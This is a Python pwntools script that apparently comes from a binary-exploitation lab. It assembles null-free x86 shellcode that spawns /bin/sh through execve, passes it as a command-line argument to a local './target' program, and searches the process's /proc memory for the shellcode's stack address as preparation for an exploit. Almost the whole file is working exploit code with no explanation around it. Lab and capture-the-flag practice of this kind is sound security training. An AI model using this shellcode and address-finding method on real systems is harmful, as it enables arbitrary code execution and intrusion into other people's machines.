#!/usr/bin/env python3
from pwn import *

# Configuration
context.arch = 'i386'
context.log_level = 'info'

# Null-free shellcode from lab3
shellcode = asm('''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
''')

print(f"[*] Shellcode bytes: {shellcode.hex()}")
print(f"[*] First few bytes (jhh): {shellcode[:3].hex()}")

# Write shellcode to file for searching
with open('shellcode.bin', 'wb') as f:
    f.write(shellcode)

# Create process with shellcode in argv[1]
argv_with_shellcode = ['./target', shellcode]

# Let's manually search for the pattern in memory
# Use a simple script to find where argv[1] is located
print("[*] Starting target with shellcode in argv[1]...")

# Use a more conservative approach - start gdb, find argv, then calculate address
import subprocess
import time

# Start the process in background
proc = subprocess.Popen(['./target'] + [shellcode], stdin=subprocess.PIPE, env={})
time.sleep(0.1)  # Let it start

# Search in /proc/PID/maps for stack location
with open(f'/proc/{proc.pid}/maps', 'r') as f:
    maps = f.read()
    print(f"[*] Process {proc.pid} memory maps:")
    for line in maps.split('\n'):
        if 'stack' in line or 'heap' in line:
            print(f"    {line}")

# Now search memory for our shellcode pattern
pattern = shellcode[:8]  # First 8 bytes should be unique enough
print(f"[*] Searching for pattern: {pattern.hex()}")

try:
    with open(f'/proc/{proc.pid}/mem', 'rb') as mem:
        # Read stack area - typically around 0xffff0000
        for addr in range(0xffff0000, 0x100000000, 0x1000):
            try:
                mem.seek(addr)
                data = mem.read(0x1000)
                if pattern in data:
                    offset = data.find(pattern)
                    found_addr = addr + offset
                    print(f"[+] Found shellcode at: {hex(found_addr)}")
            except:
                continue
except Exception as e:
    print(f"[-] Error searching memory: {e}")

proc.terminate()
proc.wait()